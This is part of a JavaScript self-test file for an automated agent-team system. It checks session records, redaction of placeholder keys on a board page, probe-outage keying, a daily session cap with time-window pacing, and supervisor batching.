    h.open(); h.exec('CREATE TABLE sessions (id TEXT PRIMARY KEY, routine TEXT NOT NULL, status TEXT NOT NULL, reason TEXT, prompt TEXT, job_id INTEGER, summary TEXT, result TEXT, created_at TEXT NOT NULL, started_at TEXT, ended_at TEXT, updated_at TEXT NOT NULL)');
    const s = await import(${JSON.stringify(join(Q, 'sessions.mjs'))});
    s.started({ id: '${sid}', routine: 'shift', reason: 'slot' }); s.ended('${sid}', { note: 'done' });
    console.log(JSON.stringify({ model: s.detail('${sid}').model, board: s.boardList()[0]?.model, drawer: s.boardDetail('${sid}')?.model }));`],
  { encoding: 'utf8', env: { ...process.env, HQ_DB: join(M, 'hq.db'), HQ_TRANSCRIPTS: join(M, 'projects'), AGENT_TEAM_QUALITY: join(M, 'q') } });
  let o; try { o = JSON.parse(r.stdout.trim().split('\n').at(-1)); } catch { o = { error: (r.stdout + r.stderr).slice(-400) }; }
  ok('sessions: the model a session ran on comes from its transcript (most used first, no <synthetic>), reaches the board list and drawer, and an old hq.db gets the column',
    o.model === 'claude-opus-5-5, claude-haiku-5-5' && o.board === o.model && o.drawer === o.model, JSON.stringify(o));
}

{
  // 2026-12-02: the Sessions page of the web board: a small list with the agents flow, each conversation pushed once, keys masked
  const S = join(T, 'ssboard'); mkdirSync(S, { recursive: true });
  const r = spawnSync('node', ['--input-type=module', '-e', `const q = await import(${JSON.stringify(join(Q, 'queue.mjs'))}); const s = await import(${JSON.stringify(join(Q, 'sessions.mjs'))}); const h = await import(${JSON.stringify(join(Q, 'hqdb.mjs'))});
    const key = 'gh' + 'p_' + 'a'.repeat(36);
    for (let i = 0; i < 70; i++) { const j = q.enqueue({ routine: 'shift', reason: 'redo R-20261202-' + i + ' token=' + key + ' ' + 'x'.repeat(300) }); q.begin(j, 'abcdef' + String(i).padStart(2, '0') + '-0000'); q.finish(j, { result: 'done' }); }
    const list = s.boardList();
    const todo = s.toPush(); h.cursor('board:session:' + todo[0], 'x');
    console.log(JSON.stringify({ n: list.length, bytes: JSON.stringify(list).length, leak: JSON.stringify(list).includes(key), masked: list[0].reason.includes('token=[hidden]'), todo: todo.length, after: s.toPush().length,
      red: s.redact('Bearer ' + 'sk-' + 'ant-abcdefghijkl and password: hunter2 and ' + 'f'.repeat(40)), detail: s.boardDetail(todo[1])?.messages.length }));`],
  { encoding: 'utf8', env: { ...process.env, HQ_DB: join(S, 'hq.db'), HQ_TRANSCRIPTS: join(S, 'none'), AGENT_TEAM_QUALITY: join(S, 'q') } });
  let o; try { o = JSON.parse(r.stdout.trim().split('\n').at(-1)); } catch { o = { error: (r.stdout + r.stderr).slice(-400) }; }
  ok('sessions board: the list carries the latest 60 sessions, small enough for the flow push, with every key-shaped string masked',
    o.n === 60 && o.bytes < 40000 && o.leak === false && o.masked === true && !/sk-ant-a|hunter2|f{40}/.test(o.red ?? 'sk-ant-a'), JSON.stringify(o));
  ok('sessions board: each ended session is owed to the board once (a pushed one leaves toPush); a session with no transcript still has a detail',
    o.todo === 70 && o.after === 69 && o.detail === 0, JSON.stringify(o));
}

{
  // 2026-12-02 (ADR 0014): the coordinator syncs the public engine repo at most every 6 h, online only, and shows the result as a channel
  const src = readFileSync(join(Q, 'coordinator.mjs'), 'utf8');
  ok('public sync: the coordinator runs scripts/public-sync.mjs --push from its own clone at most every PUBLIC_SYNC_H hours, never offline, and notes the result as the public-sync channel',
    /if \(!offline\(\)\) await step\('public sync', \(\) => publicSync\(nowMs\)\)/.test(src) && /const PUBLIC_SYNC_H = 6;/.test(src)
    && /cursor\('public-sync:at'\) \?\? 0\) < PUBLIC_SYNC_H \* 36e5\) return;/.test(src) && /join\(ROOT, 'scripts\/public-sync\.mjs'\), '--push'/.test(src) && /note\('public-sync', r\.status === 0/.test(src), '');
}

{
  // 2026-12-02: routine sessions are no longer imported into the desktop app; the board's Sessions page and hq.db show them
  const src = readFileSync(join(Q, 'tick.mjs'), 'utf8');
  ok('tick: no routine session is opened in the desktop app (no claude://resume import)', !/claude:\/\/resume/.test(src), '');
}

{
  // 2026-11-30: the box went off the network, only the owner could switch it back on, and the probe key held the hour: a shift an hour for 10 h
  const { probeEvent } = await import(join(Q, 'coordinator.mjs'));
  const bad = (at, err = 'HTTP 530') => ({ at, ok: false, failing: [`umami (tracker host, build-box tunnel): ${err}`] });
  const good = (at) => ({ at, ok: true, failing: [] });
  const keys = new Set();
  for (let h = 0; h < 10; h++) for (const m of ['05', '20', '35', '50']) keys.add(probeEvent([bad(`2026-11-30T${String(h).padStart(2, '0')}:${m}:00Z`), bad(`2026-11-30T${String(h).padStart(2, '0')}:${m}:30Z`, h % 2 ? 'TimeoutError' : 'HTTP 530')]).key);
  const wider = probeEvent([bad('a'), { at: 'b', ok: false, failing: ['site home: HTTP 500', 'umami (tracker host, build-box tunnel): HTTP 530'] }]);
  ok('probe outage: ten hours of the same failing probe are one key (no clock, no error text in it), so one shift; a wider failure is a new key; one failure or a failure after a good probe owes nothing; two good probes end the outage',
    keys.size === 1 && /^probe:[0-9a-f]{8}$/.test([...keys][0]) && wider.key !== [...keys][0] && probeEvent([bad('a')]) === null && probeEvent([good('a'), bad('b')]) === null
    && probeEvent([bad('a'), good('b')]) === null && probeEvent([good('a'), good('b')]).recovered === true, JSON.stringify([[...keys], wider]));
  const src = readFileSync(join(Q, 'coordinator.mjs'), 'utf8');
  ok('probe outage: the coordinator keys the probe shift by probeEvent alone and forgets the keys only on recovery',
    /const ev = probeEvent\(probes\);\s*\n\s*if \(ev\?\.recovered\) \{ if \(forget\('probe:'\)\)/.test(src) && /else if \(ev && firstTime\(ev\.key\)\)/.test(src) && !/firstTime\(`probe:/.test(src), '');
}

const scripts = readdirSync(Q).filter((f) => /\.(mjs|sh)$/.test(f));
const missing =scripts.filter((f) => !COVERED.has(f));
ok('coverage: every quality script has selftest cases', missing.length === 0, missing.join(', '));

// ---- token-cost 2026-11-30: a job that names its own work gets no pick-your-work sections at start ----
{
  const gsrcJ = readFileSync(join(ROOT, 'scripts/agent-team-gate.sh'), 'utf8');
  const fn = (gsrcJ.match(/^job_names_work\(\) \{[\s\S]*?^\}/m) ?? [''])[0];
  const skips = (reason) => spawnSync('bash', ['-c', fn + '\njob_names_work && echo skip || echo print'], { encoding: 'utf8', env: { ...process.env, HQ_JOB_REASON: reason } }).stdout.trim();
  ok('start prints no open-PR, high/urgent, inbox or the owner-answer section for a job whose every reason names its work (duty, row, assignment, redo, probe-fail); a slot, qa, inbox or empty reason still gets them',
    fn.length > 0 && skips('duty token-cost @hq') === 'skip' && skips('row T-9 @hq + redo R-1 @hq') === 'skip' && skips('') === 'print' && skips('slot 10:07') === 'print'
    && skips('duty a @hq + slot 10:07') === 'print' && skips('inbox x @owner') === 'print' && skips('qa x') === 'print'
    && /if job_names_work; then\n\s+high=""/.test(gsrcJ));
}


// ---- daily session budget: exercise the actual launcher with a local model stub ----
{
  const budget = join(T, 'session-limit');
  const bin = join(budget, 'bin');
  const tickState = join(budget, 'tick');
  const quality = join(budget, 'quality');
  for (const folder of [bin, tickState, quality]) mkdirSync(folder, { recursive: true });
  writeFileSync(join(bin, 'claude'), '#!/bin/sh\nexit 0\n', { mode: 0o755 });
  writeFileSync(join(quality, 'health-probe.jsonl'), JSON.stringify({ at: new Date().toISOString(), ok: true, failing: [] }) + '\n');
  const shift = 'archestack-autopilot-20m';
  const studio = 'archestack-studio';
  for (const routine of [shift, studio]) {
    writeFileSync(join(tickState, routine + '.json'), JSON.stringify({ watchdogAt: new Date().toISOString() }));
  }
  const fixture = { ...env, HQ_DB: join(budget, 'hq.db'), TICK_STATE: tickState, AGENT_TEAM_QUALITY: quality,
    PATH: bin + ':' + process.env.PATH, HQ_WORKDIR: ROOT };
  delete fixture.HQ_MAX_DAILY_SESSIONS;
  const run = (clock, routine = shift, verdict = 'GO named task', overrides = {}, extra = ['--job', '1', '--reason', 'row T-1']) => {
    const result = spawnSync(process.execPath, [join(Q, 'tick.mjs'), routine, ...extra], { encoding: 'utf8', timeout: 10_000,
      env: { ...fixture, TICK_NOW: clock, TICK_GATE: "printf '%s\\n' '" + verdict + "'", ...overrides } });
    return result.stdout + (result.status ? result.stderr : '');
  };
  const early = run('2026-12-08 07:59');
  const idle = run('2026-12-08 08:00', shift, 'IDLE no target');
  const times = ['08:00', '09:12', '10:24', '11:36', '12:48', '14:00', '15:12', '16:24', '17:36', '18:48'];
  const first = run('2026-12-08 ' + times[0]);
  const paced = run('2026-12-08 09:11', studio);
  const starts = [first, ...times.slice(1).map((time, index) => run('2026-12-08 ' + time, index % 2 ? shift : studio))];
  const over = run('2026-12-08 19:59', studio);
  const late = run('2026-12-08 20:00');
  const newDay = run('2026-12-09 08:00', studio);
  ok('daily sessions: an idle gate is free, the UTC+7 window and 72-minute spacing are enforced, and ten shared starts survive fresh launcher processes',
    /SESSION_WAIT outside/.test(early) && /GATED IDLE/.test(idle) && /SESSION_WAIT next start at 09:12/.test(paced)
    && starts.every((output) => /^STARTED /m.test(output)) && /daily session limit reached \(10\/10 used\)/.test(over)
    && /SESSION_WAIT outside/.test(late) && /^STARTED /m.test(newDay), JSON.stringify([early, idle, starts, paced, over, late, newDay]));
  const bad = run('2026-12-09 09:30', shift, 'GO named task', { HQ_MAX_DAILY_SESSIONS: '2.5' });
  const stopped = run('2026-12-09 09:30', shift, 'GO named task', { HQ_MAX_DAILY_SESSIONS: '0' });
  const lowered = run('2026-12-09 10:00', shift, 'GO named task', { HQ_MAX_DAILY_SESSIONS: '1' });
  const legacy = run('2026-12-09 20:05', shift, 'GO named task', {}, ['--at', '20:00', '--dry']);
  ok('daily sessions: the env override can lower the existing cap or pause starts, invalid config fails closed, and rollback ticks follow the same window',
    /must be a non-negative integer/.test(bad) && /disabled/.test(stopped) && /daily session limit reached \(1\/1 used\)/.test(lowered)
    && /SESSION_WAIT outside/.test(legacy), JSON.stringify([bad, stopped, lowered, legacy]));
  const concurrent = (routine) => new Promise((resolve) => {
    const child = spawn(process.execPath, [join(Q, 'tick.mjs'), routine, '--job', '2', '--reason', 'row T-2'], {
      env: { ...fixture, TICK_NOW: '2026-12-10 08:00', TICK_GATE: "printf '%s\\n' 'GO named task'" },
    });
    let output = '';
    child.stdout.on('data', (chunk) => { output += chunk; });
    child.on('close', () => resolve(output));
  });
  const race = await Promise.all([concurrent(shift), concurrent(studio)]);
  ok('daily sessions: two routine launchers racing for the same start reserve it at most once',
    race.filter((output) => /^STARTED /m.test(output)).length === 1
    && race.filter((output) => /SESSION_WAIT next start at 09:12/.test(output)).length === 1, JSON.stringify(race));
}


// ---- fewer sessions (the owner 2026-12-09): the no-change gate, the urgent lane, the supervisor's batch ----
{
  const tl = await import(join(Q, 'tick-lib.mjs'));
  const p = (reason, gateLine = 'GO (1 of 3 slots taken) · bound: duty drain', refs = 'r1') => tl.workPrint({ routine: 'archestack-autopilot-20m', reason, gateLine, refs });
  ok('fewer sessions: the work print ignores clock slots, reason order, slot counts and the seat, and moves with the reasons, the bound work and the remote heads',
    p('slot 10:07 + redo R-1 + duty drain @hq') === p('duty drain @hq + redo R-1') && p('x', 'GO (2 of 3 slots taken) · bound: y') === p('x', 'GO (0 of 3 slots taken) · bound: y')
    && tl.workPrint({ routine: 's', gateLine: 'GO studio behind=1 open=0 seat: GO 41%' }) === tl.workPrint({ routine: 's', gateLine: 'GO studio behind=1 open=0 seat: GO 77%' })
    && p('redo R-1') !== p('redo R-2') && p('x', 'GO · bound: a') !== p('x', 'GO · bound: b') && p('x', undefined, 'r1') !== p('x', undefined, 'r2'));
  const now = Date.parse('2026-12-09T10:00:00Z'); const last = { print: 'abc', at: '2026-12-09T05:00:00Z' };
  ok('fewer sessions: the same print within 12 h is IDLE, a new print, an urgent job or an older start is not',
    /^IDLE unchanged since the last start 300 min ago/.test(tl.unchangedSince({ print: 'abc', last, nowMs: now }) ?? '')
    && tl.unchangedSince({ print: 'abd', last, nowMs: now }) === null && tl.unchangedSince({ print: 'abc', last, nowMs: now, urgent: true }) === null
    && tl.unchangedSince({ print: 'abc', last, nowMs: now + 8 * 36e5 }) === null && tl.unchangedSince({ print: 'abc', last: null, nowMs: now }) === null);
  ok('fewer sessions: urgent = a severe redo, a failing probe or the owner\'s own line; a plain redo, a slot or an assignment is paced',
    tl.isUrgent('redo-severe R-1 @site') && tl.isUrgent('slot 10:07 + probe-fail umami @site') && tl.isUrgent('inbox: a new line from the owner @owner')
    && !tl.isUrgent('redo R-1 @hq') && !tl.isUrgent('slot 10:07') && !tl.isUrgent('assignment A-1 @studio') && !tl.isUrgent(''));

  const F = join(realpathSync(T), 'fewer'); const fb = join(F, 'bin'); const fq = join(F, 'quality'); const ft = join(F, 'tick');
  for (const d of [fb, fq, ft]) mkdirSync(d, { recursive: true });
  writeFileSync(join(fb, 'claude'), '#!/bin/sh\nexit 0\n', { mode: 0o755 });
  writeFileSync(join(fq, 'health-probe.jsonl'), JSON.stringify({ at: new Date().toISOString(), ok: true, failing: [] }) + '\n');
  writeFileSync(join(ft, 'archestack-autopilot-20m.json'), JSON.stringify({ watchdogAt: new Date().toISOString() }));
  const fx = { ...env, HQ_DB: join(F, 'hq.db'), TICK_STATE: ft, AGENT_TEAM_QUALITY: fq, PATH: fb + ':' + process.env.PATH, HQ_WORKDIR: ROOT, HQ_MAX_DAILY_SESSIONS: '10' };
  const go = (clock, reason, refs, id) => { const r = spawnSync(process.execPath, [join(Q, 'tick.mjs'), 'archestack-autopilot-20m', '--max-running', '9', '--job', String(id), '--reason', reason],
    { encoding: 'utf8', timeout: 10_000, env: { ...fx, TICK_NOW: clock, TICK_REFS: refs, HQ_JOB_REASON: reason, TICK_GATE: "printf '%s\\n' 'GO (0 of 3 slots taken) · bound: duty drain'" } }); return r.stdout + (r.status ? r.stderr : ''); };
  const a1 = go('2026-12-11 08:00', 'duty drain @hq', 'h1', 1);
  const a2 = go('2026-12-11 09:30', 'duty drain @hq', 'h1', 2);
  const a3 = go('2026-12-11 09:31', 'duty drain @hq', 'h2', 3);
  const a4 = go('2026-12-11 09:40', 'redo-severe R-9 @site', 'h2', 4);
  const a5 = go('2026-12-11 22:00', 'probe-fail umami @site', 'h2', 5);
  const a6 = go('2026-12-11 22:01', 'redo R-3 @hq', 'h3', 6);
  ok('fewer sessions: a GO that repeats the last start with no new push is answered IDLE with no model; a new head starts it; urgent work starts past the pacing and the window, plain work does not',
    /^STARTED /m.test(a1) && /^GATED IDLE unchanged since the last start/m.test(a2) && /^STARTED /m.test(a3) && /^STARTED /m.test(a4) && /^STARTED /m.test(a5) && /^SESSION_WAIT outside/m.test(a6),
    JSON.stringify([a1, a2, a3, a4, a5, a6]));

  const sq = join(F, 'sup'); mkdirSync(sq, { recursive: true });
  const sup = () => node('quality.mjs', ['precheck', 'supervisor'], undefined, { AGENT_TEAM_QUALITY: sq }).stdout;
  const R = (routine, h, result = 'done') => ({ at: new Date(Date.now() - h * 36e5).toISOString(), run_id: `${routine}@${h}`, routine, who: routine, did: 'x', result });
  const putS = (recs) => writeFileSync(join(sq, 'runs.jsonl'), recs.map((r) => JSON.stringify(r)).join('\n') + '\n');
  putS([R('supervisor', 3), R('shift', 2), R('shift', 1), R('supervisor', 0.5, 'no-change')]); const g1 = sup();
  putS([R('supervisor', 3), ...[2.5, 2, 1.5, 1, 0.8, 0.6].map((h) => R('shift', h))]); const g2 = sup();
  putS([R('supervisor', 14), R('shift', 13)]); const g3 = sup();
  ok('fewer sessions: the supervisor gathers runs (a skipped run does not reset the batch) and opens at 6 runs or after 12 h',
    /^IDLE gathering a batch: 2 run/m.test(g1) && /^JOBS grade:6 runs/m.test(g2) && /^JOBS grade:1 runs/m.test(g3), JSON.stringify([g1, g2, g3]));
}

// ---- a shift slot's run is a shift even when its WHO starts with "lead" (2026-12-09: shift-s1@2026-12-09T1507, WHO "lead s1", got a false LEAD signal) ----
{
  const Ld = await import(join(Q, 'lead.mjs'));
  const r = { at: '2026-12-09T08:12:39Z', run_id: 'shift-s1@2026-12-09T1507', routine: 'lead', who: 'lead s1', item: 'A-20261209-2', did: 'did: rebased #1674 · Advanced: E13', links: [] };
  const realLead = { ...r, run_id: 'lead@2026-12-09T1500', who: 'lead' };
  ok('lead signals: a run in a shift slot (run id shift-…) is not judged as a lead run, whatever its WHO; a real lead run with no Expect line still is',
    !Ld.isLead(r) && Ld.vagueLeads([r], '2026-12-01').length === 0 && Ld.vagueLeads([realLead], '2026-12-01').length === 1, JSON.stringify(Ld.vagueLeads([r, realLead], '2026-12-01')));
  const gate = readFileSync(join(Q, '..', 'agent-team-gate.sh'), 'utf8');
  ok('agent-team-gate report: a slot run id shift-… sets routine=shift after the WHO case', /case "\$run_id" in shift-\*\) routine=shift ;; esac/.test(gate));
}

rmSync(T, { recursive: true, force: true });
console.log(fails ? `selftest: ${fails} FAILED` : 'selftest: all passed');
process.exit(fails ? 1 : 0);
